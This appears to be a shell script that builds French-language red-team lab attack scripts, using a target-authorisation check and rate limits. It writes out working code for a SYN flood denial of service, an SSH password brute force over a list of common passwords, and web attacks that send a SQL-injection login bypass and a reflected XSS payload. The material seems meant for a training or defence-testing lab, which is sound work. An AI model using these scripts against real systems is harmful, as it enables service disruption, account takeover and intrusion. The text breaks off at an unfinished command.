cat > redteam/attacks/syn_flood.py <<'EOF'
"""Attaque 2 — Deni de service SYN Flood (version laboratoire, debit plafonne)."""
import time
from scapy.all import IP, TCP, send, RandShort
from config import TARGET, WEB_PORT, assert_authorized


def syn_flood(target, port, nb_paquets=300, pause=0.01):
    assert_authorized(target)
    print(f"[flood] Envoi de {nb_paquets} paquets SYN vers {target}:{port}...")
    for i in range(nb_paquets):
        send(IP(dst=target) / TCP(dport=port, sport=RandShort(), flags="S"), verbose=0)
        if (i + 1) % 50 == 0:
            print(f"  ... {i + 1} paquets envoyes")
        time.sleep(pause)
    print(f"[flood] Termine. {nb_paquets} paquets SYN envoyes.")


if __name__ == "__main__":
    syn_flood(TARGET, WEB_PORT)
EOF

cat > redteam/attacks/brute_ssh.py <<'EOF'
"""Attaque 3 — Force brute SSH sur le compte 'labuser' (version laboratoire)."""
import paramiko
from config import TARGET, SSH_PORT, assert_authorized


def tente_connexion(target, user, pwd):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(target, port=SSH_PORT, username=user, password=pwd,
                       timeout=3, allow_agent=False, look_for_keys=False)
        return True
    except paramiko.AuthenticationException:
        return False
    finally:
        client.close()


def brute_ssh(target, user="labuser", passwords=None):
    assert_authorized(target)
    if passwords is None:
        passwords = ["admin", "123456", "root", "toor", "letmein", "qwerty", "Password123"]
    print(f"[brute] Cible {user}@{target}:{SSH_PORT} — {len(passwords)} essais...")
    for pwd in passwords:
        print(f"  essai : {pwd}")
        if tente_connexion(target, user, pwd):
            print(f"[brute] SUCCES — mot de passe trouve : '{pwd}'")
            return pwd
    print("[brute] Echec.")
    return None


if __name__ == "__main__":
    brute_ssh(TARGET)
EOF

cat > redteam/attacks/web_inject.py <<'EOF'
"""Attaque 4 — Injections Web SQLi et XSS sur l'application Flask (laboratoire)."""
import requests
from config import TARGET, WEB_PORT, assert_authorized

BASE = f"http://{TARGET}:{WEB_PORT}"


def sqli_login(target):
    assert_authorized(target)
    print("[sqli] Tentative de contournement sur /login...")
    payload = {"username": "admin' OR '1'='1", "password": "x"}
    r = requests.post(f"{BASE}/login", data=payload, timeout=5)
    print(f"  code {r.status_code} | {r.text.strip()}")
    print("  [+] INJECTION REUSSIE" if r.status_code == 200 and "ok" in r.text else "  [-] bloquee")


def xss_search(target):
    assert_authorized(target)
    print("[xss] Envoi d'une charge XSS sur /search...")
    payload = "<script>alert(1)</script>"
    r = requests.get(f"{BASE}/search", params={"q": payload}, timeout=5)
    print("  [+] XSS REFLECHI" if payload in r.text else "  [-] neutralise")


if __name__ == "__main__":
    sqli_login(TARGET)
    print("-" * 50)
    xss_search(TARGET)
EOF

cat > redteam/attacks/trafic_normal.py